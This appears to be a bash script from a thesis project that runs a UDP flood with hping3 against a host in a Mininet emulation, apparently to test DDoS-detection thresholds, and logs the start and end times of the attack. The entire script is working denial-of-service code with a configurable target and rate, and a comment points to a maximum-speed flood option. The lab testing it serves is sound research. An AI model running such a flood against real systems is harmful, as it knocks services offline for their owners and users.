#!/usr/bin/env bash
# Repeatable DDoS flood script for SDN4NTN Mininet tests
# Usage (inside mininet>):
#   h2 bash /home/toor/thesis/attack.sh <target_ip> [duration_sec] [interval_us]
# Example:
#   mininet> h2 bash /home/toor/thesis/attack.sh 10.0.0.9 30 1000

TARGET_IP="${1:-10.0.0.9}"
DURATION="${2:-30}"
INTERVAL_US="${3:-1000}"   # 1000 us = ~1,000 pkt/s (exceeds 200 and 500 thresholds)
PORT="80"

START_FILE="/tmp/attack_start_ts"
END_FILE="/tmp/attack_end_ts"

echo "[attack.sh] Target: ${TARGET_IP}:${PORT} | Duration: ${DURATION}s | Interval: ${INTERVAL_US}us"

# 1. Remove any stale timestamps and record exact attack onset
rm -f "${START_FILE}" "${END_FILE}"
python3 -c "import time; open('${START_FILE}','w').write(str(time.time()))"
echo "[attack.sh] Recorded start timestamp in ${START_FILE}"

# 2. Launch UDP flood in the background (use --flood instead of -i u... for max speed)
hping3 -2 -p "${PORT}" -i "u${INTERVAL_US}" "${TARGET_IP}" >/dev/null 2>&1 &
HPING_PID=$!

# 3. Ensure clean stop if interrupted with Ctrl+C
cleanup() {
    if kill -0 "${HPING_PID}" 2>/dev/null; then
        kill "${HPING_PID}" 2>/dev/null
        wait "${HPING_PID}" 2>/dev/null
    fi
    python3 -c "import time; open('${END_FILE}','w').write(str(time.time()))"
    echo "[attack.sh] Stopped flood and recorded end timestamp in ${END_FILE}"
}
trap cleanup EXIT INT TERM

# 4. Run for the configured duration
sleep "${DURATION}"